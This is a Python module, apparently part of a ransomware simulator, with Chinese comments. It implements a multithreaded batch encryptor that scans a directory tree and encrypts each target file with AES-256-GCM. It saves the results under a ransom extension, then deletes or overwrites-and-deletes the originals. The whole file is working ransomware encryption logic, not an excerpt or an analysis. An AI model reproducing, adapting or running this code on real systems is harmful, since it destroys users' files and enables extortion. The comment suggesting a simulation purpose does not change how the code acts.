"""
encryptor.py —— 批量加密执行器

流程（对每个目标文件）：

   1. 读取原文件内容
   2. AES-256-GCM 加密（per-file key 由 master key + 相对路径派生）
   3. 落盘为 <原名>.rwenc
   4. 立即试解密校验（确保可逆、密钥正确）
   5. 校验通过后才删除原文件（--shred 则先覆写再删）

并发：ThreadPoolExecutor，默认 8 线程，可通过 --threads 调整。
安全：相对路径以加密根目录为基准，绝不使用绝对路径派生密钥，保证可移植解密。
"""

from __future__ import annotations

import os
import shutil
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from typing import List

from .crypto_engine import CryptoEngine, MalwareKeyError
from .scanner import FileScanner, RANSOM_EXTENSION


@dataclass
class EncryptionStats:
    encrypted: int = 0
    skipped: int = 0
    failed: int = 0
    total_bytes: int = 0
    errors: List[str] = field(default_factory=list)


class Encryptor:
    """批量加密器。"""

    def __init__(self, master_key: bytes, threads: int = 8, shred: bool = False,
                 verify: bool = True, verbose: bool = False):
        self.master_key = master_key
        self.threads = max(1, threads)
        self.shred = shred
        self.verify = verify
        self.verbose = verbose
        self.stats = EncryptionStats()
        self._lock = threading.Lock()

    # ---------------------------------------------------------------- 单文件

    def _encrypt_one(self, root: str, path: str) -> tuple:
        """加密单个文件。返回 (状态, 说明)。状态: ok / skip / fail。"""
        try:
            relpath = os.path.relpath(path, root)
            with open(path, "rb") as fh:
                plaintext = fh.read()

            ciphertext = CryptoEngine.encrypt_bytes(self.master_key, relpath, plaintext)

            # 加密后立即试解密校验（可逆性 + 密钥正确性）
            if self.verify:
                recovered = CryptoEngine.decrypt_bytes(self.master_key, relpath, ciphertext)
                if recovered != plaintext:
                    raise MalwareKeyError("试解密校验失败，明文不一致")

            out_path = path + RANSOM_EXTENSION
            with open(out_path, "wb") as fh:
                fh.write(ciphertext)

            # 校验通过后才删除原文件
            if self.shred:
                self._shred_file(path)
            else:
                os.remove(path)

            return "ok", out_path, len(plaintext)
        except MalwareKeyError as exc:
            return "fail", f"{path}: {exc}", 0
        except Exception as exc:
            return "fail", f"{path}: {exc}", 0

    @staticmethod
    def _shred_file(path: str, passes: int = 1):
        """覆写后删除（尽力而为的擦除，SSD 上不保证彻底）。"""
        try:
            size = os.path.getsize(path)
            with open(path, "r+b") as fh:
                # 单遍随机覆写即可满足模拟需要
                fh.seek(0)
                chunk = os.urandom(4096)
                written = 0
                while written < size:
                    n = min(len(chunk), size - written)
                    fh.write(chunk[:n])
                    written += n
                fh.flush()
                os.fsync(fh.fileno())
        finally:
            os.remove(path)

    # ---------------------------------------------------------------- 批量

    def run(self, root: str, scanner: FileScanner | None = None) -> EncryptionStats:
        """加密 root 下所有目标文件。"""
        root = os.path.abspath(root)
        scanner = scanner or FileScanner()
        targets = scanner.collect(root)
        self.stats = EncryptionStats()

        if self.verbose:
            print(f"[*] 发现 {len(targets)} 个目标文件，开始加密（{self.threads} 线程）...")

        if self.threads == 1 or len(targets) <= 1:
            for path in targets:
                self._record(self._encrypt_one(root, path))
        else:
            with ThreadPoolExecutor(max_workers=self.threads) as pool:
                futures = {pool.submit(self._encrypt_one, root, p): p for p in targets}
                for fut in as_completed(futures):
                    self._record(fut.result())

        if self.verbose:
            print(f"[*] 完成：加密 {self.stats.encrypted}，跳过 {self.stats.skipped}，"
                  f"失败 {self.stats.failed}，处理 {self.stats.total_bytes} 字节")
        return self.stats

    def _record(self, result: tuple):
        status, info, nbytes = result
        with self._lock:
            if status == "ok":
                self.stats.encrypted += 1
                self.stats.total_bytes += nbytes
            elif status == "skip":
                self.stats.skipped += 1
            else:
                self.stats.failed += 1
                self.stats.errors.append(info)
